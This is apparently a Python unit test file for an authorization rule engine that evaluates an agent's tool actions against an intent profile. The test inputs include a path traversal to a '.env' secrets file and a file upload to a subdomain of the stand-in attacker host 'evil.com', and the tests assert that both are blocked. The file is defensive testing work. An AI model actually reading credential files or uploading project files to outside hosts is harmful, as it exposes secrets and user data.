# Unit tests verifying deterministic policy rule evaluation for permitted, prohibited, path/domain, and confirmation rules.
# Works by building inspected Actions and checking evaluate_rules against prohibited tools, paths, traversal, domains, and confirmation rules.
# Related to: tests authorization/rule_engine.py using authorization/action_inspector.py and authorization/action_schema.py.

from authorization.action_inspector import (
    inspect_action,
)
from authorization.action_schema import (
    DecisionType,
    IntentProfile,
)
from authorization.rule_engine import (
    evaluate_rules,
)


PROFILE = IntentProfile(
    purpose="Manage Python projects",
    permitted_tools=["read_file", "write_file", "run_command", "upload_file"],
    permitted_operations=["read", "write", "execute", "upload"],
    permitted_paths=["project/"],
    prohibited_tools=["delete_file"],
    prohibited_operations=[],
    restricted_paths=[".env", "secrets/"],
    prohibited_domains=["evil.com"],
    requires_confirmation=["run_command"],
)


def test_prohibited_tool():
    action = inspect_action(
        "delete_file",
        {"file_path": "project/main.py"},
    )
    result = evaluate_rules(action, PROFILE)
    assert result.decision == DecisionType.BLOCK
    assert result.rule_id == "R001"
    assert result.is_mandatory is True


def test_permitted_tool():
    action = inspect_action(
        "read_file",
        {"file_path": "project/main.py"},
    )
    result = evaluate_rules(action, PROFILE)
    assert result.decision == DecisionType.ALLOW
    assert result.rule_id == "R000"


def test_confirmation_required():
    action = inspect_action(
        "run_command",
        {"command": "python --version"},
    )
    result = evaluate_rules(action, PROFILE)
    assert result.decision == DecisionType.ASK
    assert result.rule_id == "R005"


def test_restricted_path_and_traversal_blocked():
    direct = inspect_action("read_file", {"file_path": ".env"})
    res_direct = evaluate_rules(direct, PROFILE)
    assert res_direct.decision == DecisionType.BLOCK
    assert res_direct.rule_id == "R006"

    traversal = inspect_action("read_file", {"file_path": "project/../.env"})
    res_traversal = evaluate_rules(traversal, PROFILE)
    assert res_traversal.decision == DecisionType.BLOCK
    assert res_traversal.rule_id == "R006"


def test_outside_permitted_path_blocked():
    action = inspect_action("read_file", {"file_path": "other_repo/app.py"})
    result = evaluate_rules(action, PROFILE)
    assert result.decision == DecisionType.BLOCK
    assert result.rule_id == "R009"


def test_prohibited_domain_and_subdomain_blocked():
    action = inspect_action(
        "upload_file",
        {"url": "https://sub.evil.com/drop", "file_path": "project/out.txt"},
    )
    result = evaluate_rules(action, PROFILE)
    assert result.decision == DecisionType.BLOCK
    assert result.rule_id == "R007"


# [RESEARCH PAPER - COMMENTED OUT: Copty et al. sensitive_data_patterns rule R008]
# def test_sensitive_data_exposure_blocked(): ...
